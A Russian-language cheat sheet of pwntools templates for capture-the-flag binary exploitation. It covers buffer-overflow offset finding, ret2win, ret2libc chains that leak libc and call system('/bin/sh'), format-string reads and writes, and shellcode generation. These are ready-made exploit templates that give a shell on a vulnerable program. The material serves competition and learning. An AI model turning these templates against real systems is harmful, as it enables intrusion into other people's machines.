# PWN — готовые шаблоны (pwntools)

## Разведка
```bash
file ./chall; checksec ./chall
strings ./chall | grep -iE 'flag|win|/bin/sh|system|cat'
nm ./chall | grep -iE 'win|flag|system'          # адреса функций
ROPgadget --binary ./chall | grep ': pop rdi'
```
Защиты и что они значат: **NX** — нельзя шелл-код на стеке (нужен ROP); **PIE** — адреса плавают (нужна утечка); **Canary** — есть защита стека (нужна утечка канарейки); нет RELRO — можно GOT overwrite.

## Скелет эксплойта
```python
from pwn import *
context.binary = e = ELF('./chall', checksec=False)
context.log_level = 'info'          # 'debug' чтобы видеть байты

# io = process('./chall')            # локально
io = remote('HOST', PORT)           # на контесте
# gdb.attach(io)                     # отладка локально

OFFSET = 40                          # найти: см. ниже
io.sendlineafter(b'> ', payload)
io.recvline()
io.interactive()
```

## Найти offset до RIP
```bash
# 1) сгенерировать паттерн
python3 -c "from pwn import *; print(cyclic(200).decode())"
# 2) скормить в gdb, посмотреть $rsp при краше, затем:
python3 -c "from pwn import *; print(cyclic_find(0x6161...))"
# или скрипт:
python3 ~/ico2027/scripts/offset_finder.py --length 200
python3 ~/ico2027/scripts/offset_finder.py --value 0x6161616c
```

## ret2win (есть функция win/flag)
```python
from pwn import *
e = ELF('./chall', checksec=False)
io = process('./chall')
payload = flat({OFFSET: e.sym['win']})       # адрес win из символов
# если нужен ret-гаджет для выравнивания стека (movaps):
# payload = flat({OFFSET: [e.sym['ret'], e.sym['win']]})
io.sendline(payload); io.interactive()
```

## ret2libc (есть system в libc, нужен /bin/sh)
```python
from pwn import *
e = ELF('./chall', checksec=False); libc = ELF('./libc.so.6', checksec=False)
io = process('./chall')
POP_RDI = next(e.search(asm('pop rdi; ret'))) if e.pie==False else ...  # или ROPgadget
# 1) утечь адрес libc через puts(puts@got):
payload = flat({OFFSET: [POP_RDI, e.got['puts'], e.plt['puts'], e.sym['main']]})
io.sendline(payload)
leak = u64(io.recvline().strip().ljust(8, b'\x00'))
libc.address = leak - libc.sym['puts']
# 2) вызвать system("/bin/sh"):
RET = next(e.search(asm('ret')))
payload = flat({OFFSET: [RET, POP_RDI, next(libc.search(b'/bin/sh')), libc.sym['system']]})
io.sendline(payload); io.interactive()
```

## Format string (printf(user_input))
```python
from pwn import *
# утечка со стека:
payload = b'%p ' * 20                          # смотри, где твой маркер
payload = b'AAAABBBB' + b'.%p'*10              # найди позицию AAAA
# чтение по адресу: %7$s  (7 = позиция)
# запись: fmtstr_payload
payload = fmtstr_payload(OFFSET_FMT, {target_addr: value})
```

## Частые примитивы
```python
p64(0xdeadbeef)      u64(data.ljust(8,b'\x00'))    # упаковка адресов
asm('pop rdi; ret')                                 # байты гаджета
cyclic(100)          cyclic_find(b'faaa')           # offset
shellcraft.sh()                                     # шеллкод (если NX off)
```

Готовые заготовки в репо: `scripts/rop_template.py`, `scripts/format_string_template.py`, `scripts/offset_finder.py`.
Справочник: `05_REPOS/PayloadsAllTheThings/` и HackTricks → Binary Exploitation.
